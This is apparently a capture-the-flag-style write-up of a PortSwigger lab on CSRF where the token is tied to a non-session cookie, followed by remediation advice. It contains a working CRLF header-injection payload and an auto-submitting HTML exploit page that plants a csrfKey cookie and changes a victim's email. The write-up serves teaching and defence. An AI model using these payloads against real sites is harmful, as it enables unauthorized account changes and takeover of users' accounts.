# CSRF Where Token Is Tied to Non-Session Cookie

**Difficulty:** Practitioner  
**Status:** Solved  
**Vulnerability:** Cross-Site Request Forgery (CSRF)  
**Related Vulnerability:** CRLF Injection / HTTP Response Header Injection

## 1. Vulnerability Overview

This lab demonstrates a CSRF vulnerability caused by improper integration of CSRF token validation with the application's authentication session.

The application uses two separate cookies:

- `session`: Identifies the authenticated user.
- `csrfKey`: Used in the CSRF token validation mechanism.

The application also requires a `csrf` parameter in the email change request.

However, the CSRF token is associated with the `csrfKey` cookie rather than being properly bound to the authenticated user's session.

An attacker can obtain a valid `csrfKey` and its matching CSRF token from their own account.

The application also contains a CRLF injection vulnerability in its search functionality. This allows an attacker to inject an additional `Set-Cookie` response header and overwrite the victim's `csrfKey` cookie.

By combining cookie injection with a malicious HTML form, an attacker can perform an unauthorized email change in another user's authenticated session.

## 2. Source & Sink Identification

**Primary Vulnerable Endpoint:**

```http
POST /my-account/change-email
```

**Relevant Parameters and Cookies:**

| Name | Location | Purpose |
|---|---|---|
| `session` | Cookie | Authenticated user session |
| `csrfKey` | Cookie | CSRF token validation cookie |
| `csrf` | POST body | CSRF protection token |
| `email` | POST body | New email address |
| `search` | URL parameter | Search input reflected in a response header |

**Source:**

The `search` parameter accepts user-controlled input.

**Secondary Vulnerable Behavior:**

The application reflects the search input into the HTTP response's `Set-Cookie` header.

**Primary Sink:**

The email change functionality modifies the authenticated user's account information.

## 3. Vulnerable Request Analysis

I started by logging in to the application using the provided Wiener account.

```text
Username: wiener
Password: peter
```

I captured the email change request using Caido.

### Original Request

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=WIENER_SESSION; csrfKey=WIENER_CSRF_KEY

email=test1%40gmail.com&csrf=WIENER_CSRF_TOKEN
```

The request contained two important cookies:

- `session`: Authentication cookie.
- `csrfKey`: Additional cookie used for CSRF validation.

The request body also contained a separate CSRF token.

## 4. Cross-Account CSRF Token Testing

To understand how the application validated the CSRF token, I used the two available accounts.

**Account 1:**

```text
Username: wiener
Password: peter
```

**Account 2:**

```text
Username: carlos
Password: montoya
```

### Step 1: Capture Both Accounts' Requests

First, I captured the email change request from Wiener's account using Caido.

Then I logged in to Carlos's account and captured another email change request.

I collected the following values:

| Value | Wiener | Carlos |
|---|---|---|
| Session cookie | Session A | Session B |
| CSRF cookie | Key A | Key B |
| CSRF body token | Token A | Token B |

### Step 2: Replace CSRF Values

I returned to Wiener's original request.

I kept Wiener's session cookie unchanged but replaced both CSRF-related values with Carlos's values.

**Modified Request:**

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=WIENER_SESSION; csrfKey=CARLOS_CSRF_KEY

email=test2%40gmail.com&csrf=CARLOS_CSRF_TOKEN
```

### Step 3: Observe the Response

I sent the modified request through Caido.

The server returned:

```http
HTTP/1.1 302 Found
```

This indicated that the request was accepted for processing. I also checked the account state rather than relying only on the redirect response.

**Observation:**

The CSRF key and token obtained from Carlos could be used with Wiener's authenticated session.

This suggested that the CSRF validation mechanism was not properly tied to the authenticated user session.

However, the remaining challenge was to make the victim's browser use an attacker-controlled `csrfKey`.

## 5. Search Functionality Investigation

After identifying the relationship between `csrfKey` and the CSRF token, I investigated other application functionality that might allow cookie manipulation.

I focused on the search functionality.

### Step 1: Submit a Normal Search Request

I entered:

```text
TEST123
```

in the application's search box.

Using Caido, I inspected the resulting response.

**Response:**

```http
HTTP/1.1 200 OK
Set-Cookie: LastSearchTerm=TEST123; Secure; HttpOnly
Content-Type: text/html; charset=utf-8
```

### Important Observation

The search input was reflected in the HTTP response's `Set-Cookie` header.

The relationship was:

```text
Search input: TEST123
        |
        v
HTTP Response:
Set-Cookie: LastSearchTerm=TEST123
```

This was an important finding because the application was placing user-controlled input into an HTTP response header.

I decided to investigate whether it was possible to inject an additional response header using CRLF characters.

## 6. CRLF Injection Testing

### What is CRLF Injection?

CRLF stands for:

- CR: Carriage Return (`\r`)
- LF: Line Feed (`\n`)

HTTP headers are separated by CRLF characters.

For example:

```http
HTTP/1.1 200 OK
Set-Cookie: LastSearchTerm=TEST123
Content-Type: text/html
```

If an application inserts untrusted input into a response header without properly handling CRLF characters, an attacker may be able to terminate the existing header and inject a new header.

This technique is known as HTTP Response Header Injection or CRLF Injection.

### Important URL Encodings

| Encoded value | Meaning |
|---|---|
| `%0d` | Carriage Return |
| `%0a` | Line Feed |
| `%20` | Space |
| `%3b` | Semicolon |

### Step 1: Test the Search Parameter

I modified the search parameter in Caido Repeater:

```http
GET /?search=test%0d%0aSet-Cookie:%20csrfKey=ATTACKER_CSRF_KEY%3b%20SameSite=None HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

### Step 2: Inspect the Response

The server returned:

```http
HTTP/1.1 200 OK
Set-Cookie: LastSearchTerm=test
Set-Cookie: csrfKey=ATTACKER_CSRF_KEY; SameSite=None; Secure; HttpOnly
Content-Type: text/html; charset=utf-8
```

**Result: CRLF Injection Confirmed.**

The response contained two separate `Set-Cookie` headers.

The first was the application's original cookie.

The second was the injected `csrfKey` cookie.

This confirmed that I could influence the cookies stored by a browser through the vulnerable search functionality.

## 7. Exploit Development

After confirming the CRLF injection vulnerability, I combined it with the CSRF vulnerability.

The attack required two separate actions:

1. Inject the attacker's `csrfKey` into the victim's browser.
2. Automatically submit an email change form containing the matching CSRF token.

### Step 1: Collect a Matching CSRF Pair

I used Wiener's account to obtain a matching pair:

```text
csrfKey = WIENER_CSRF_KEY
csrf    = WIENER_CSRF_TOKEN
```

These values were collected from the same account.

### Step 2: Understand Cookie Injection

The attacker-controlled `csrfKey` was injected through the search parameter.

The browser received a response containing:

```http
Set-Cookie: csrfKey=WIENER_CSRF_KEY; SameSite=None; Secure; HttpOnly
```

Because this response came from the vulnerable target domain, the browser stored the cookie for that domain.

The existing cookie with the same name and matching cookie scope was replaced.

**Important distinction:**

I did not send the CSRF cookie directly as a search parameter.

Instead, I used the search parameter to make the server issue a new `Set-Cookie` response header.

The browser then stored the cookie automatically.

### Step 3: Prepare the Final CSRF Form

After the cookie injection, the browser needed to submit the actual email change request.

The POST body contained:

```text
email=attacker@gmail.com
csrf=WIENER_CSRF_TOKEN
```

The browser automatically included the existing victim session cookie and the newly injected CSRF cookie.

## 8. Proof of Concept (PoC)

I hosted the following HTML page on the PortSwigger Exploit Server.

### Final Exploit HTML

```html
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC</title>
</head>
<body>

    <h3>CSRF Cookie Injection PoC</h3>

    <form action="https://LAB-ID.web-security-academy.net/my-account/change-email"
          method="POST">

        <input type="hidden"
               name="email"
               value="csrfattacker@gmail.com">

        <input type="hidden"
               name="csrf"
               value="WIENER_CSRF_TOKEN">

    </form>

    <img src="https://LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=WIENER_CSRF_KEY%3b%20SameSite=None"
         onerror="document.forms[0].submit()">

</body>
</html>
```

**Note:** The actual lab hostname and matching Wiener CSRF values were used in the working PoC. Replace the placeholders with fresh values from the same lab instance when reproducing the test.

### Exploit Execution

1. Obtained a matching `csrfKey` and CSRF token from Wiener.
2. Created a hidden POST form targeting the email change endpoint.
3. Added the matching CSRF token to the form.
4. Added an image request targeting the vulnerable search endpoint.
5. Used CRLF injection to introduce an additional `Set-Cookie` response header.
6. The browser stored the attacker-controlled `csrfKey`.
7. The image request failed because the response contained HTML rather than an image.
8. The `onerror` event automatically submitted the form.
9. The victim's browser sent the request using its own authenticated session and the injected CSRF cookie.
10. The server accepted the request.
11. The victim's email address was changed successfully.

## 9. Payload Breakdown

### A. Cookie Injection

```text
search=test%0d%0aSet-Cookie:%20csrfKey=WIENER_CSRF_KEY%3b%20SameSite=None
```

Breakdown:

| Component | Purpose |
|---|---|
| `test` | Normal search input |
| `%0d%0a` | Introduces a new header line |
| `Set-Cookie:` | Creates an additional cookie response header |
| `csrfKey=WIENER_CSRF_KEY` | Sets the attacker's CSRF cookie value |
| `%3b` | Separates cookie attributes |
| `SameSite=None` | Allows the cookie to be sent in cross-site contexts, subject to browser cookie policies |

The server's response also included `Secure` and `HttpOnly` attributes.

### B. Image Request

```html
<img src="https://TARGET/?search=CRLF_PAYLOAD">
```

The browser sends a GET request to the target search endpoint.

The response sets the injected cookie.

### C. Error Event Handler

```javascript
onerror="document.forms[0].submit()"
```

The search endpoint returns HTML instead of an image.

The browser fails to load the response as an image and triggers the `onerror` event.

This event automatically submits the first form in the HTML document.

### D. Automatic Form Submission

```javascript
document.forms[0].submit();
```

Submits the email change form without requiring any interaction from the victim.

### E. CSRF Form Parameters

```html
<input type="hidden" name="email" value="csrfattacker@gmail.com">

<input type="hidden" name="csrf" value="WIENER_CSRF_TOKEN">
```

The first parameter specifies the email address to be changed.

The second parameter contains the valid CSRF token matching the injected `csrfKey` cookie.

## 10. How the Complete Attack Works

```text
Attacker logs in as Wiener
             |
             v
Collects matching csrfKey and csrf token
             |
             v
Identifies search parameter reflection
             |
             v
Tests CRLF injection in search parameter
             |
             v
Confirms additional Set-Cookie header injection
             |
             v
Creates malicious HTML page
             |
             v
Victim visits exploit page
             |
             v
Image request goes to vulnerable search endpoint
             |
             v
CRLF injection sets Wiener's csrfKey in victim's browser
             |
             v
Image loading fails
             |
             v
onerror triggers automatic form submission
             |
             v
POST request contains:

Victim's session cookie
Wiener's csrfKey
Wiener's matching csrf token
Attacker-controlled email
             |
             v
Server accepts the CSRF token
             |
             v
Victim's email address changes
             |
             v
CSRF successfully exploited
```

## 11. Important Investigation Observations

During this lab, several observations helped identify and understand the vulnerabilities.

**Observation 1:**

The application used both a `session` cookie and a separate `csrfKey` cookie.

This suggested that CSRF validation might depend on a non-session cookie.

**Observation 2:**

Replacing both the CSRF cookie and body token with values collected from another account resulted in an accepted request.

This indicated that the token pair was not properly bound to the authenticated session.

**Observation 3:**

A normal search request caused the search input to appear in the `Set-Cookie` response header.

This identified a potential HTTP response header injection point.

**Observation 4:**

Injecting CRLF characters produced an additional `Set-Cookie` response header.

This confirmed that the search functionality was vulnerable to CRLF-based header injection.

**Observation 5:**

The injected cookie was stored by the browser before the form submission was triggered through the image error handler.

This allowed the final POST request to contain the attacker-controlled CSRF cookie.

## 12. Impact

An attacker may be able to perform unauthorized account modifications against authenticated users.

Potential impacts include:

- Changing a victim's email address.
- Modifying other sensitive account settings protected by the same CSRF validation mechanism.
- Potential account takeover if email changes affect password recovery or account verification.

The actual impact depends on the application's account recovery and email verification mechanisms.

## 13. Remediation

### CSRF Protection

- Bind CSRF tokens to the authenticated user's session.
- Reject tokens that do not belong to the current session.
- Validate CSRF tokens for every state-changing request.
- Use unpredictable, cryptographically secure tokens.

### Cookie Security

- Avoid relying solely on an unbound double-submit cookie pattern.
- Consider signed, session-bound CSRF tokens.
- Configure `SameSite` cookies as an additional defense.
- Use appropriate `Secure` and `HttpOnly` attributes.

### CRLF Injection Prevention

- Reject or safely encode CR (`\r`) and LF (`\n`) characters in untrusted input used in HTTP headers.
- Never concatenate untrusted input directly into response headers.
- Use framework-provided APIs for setting cookies and response headers.
- Validate all user-controlled input before using it in header values.

## 14. Key Learning Points

1. A CSRF token can be associated with a cookie without being properly tied to the authenticated session.
2. Cross-account token substitution is useful for testing whether tokens are session-bound.
3. User input reflected in an HTTP response header can be an indicator of potential header injection.
4. CRLF characters can be used to terminate an existing response header and inject additional headers when input handling is vulnerable.
5. A `Set-Cookie` response header can cause the browser to store or replace a cookie for the response's domain and matching cookie scope.
6. Search parameters can become an injection point even when they appear unrelated to authentication functionality.
7. An image request can trigger a cookie-setting response, while its `onerror` handler can trigger a subsequent form submission.
8. `HttpOnly` prevents JavaScript from reading a cookie, but does not prevent the browser from automatically sending it.
9. `SameSite=None; Secure` can allow a cookie to participate in cross-site requests, subject to browser privacy policies.
10. Successful CSRF testing requires verifying the final account state, not relying exclusively on an HTTP 302 response.

**Final Result:** Lab successfully solved by combining CRLF-based cookie injection with a CSRF attack. An attacker-controlled `csrfKey` was injected into the victim's browser, allowing a matching CSRF token from another account to be accepted within the victim's authenticated session.
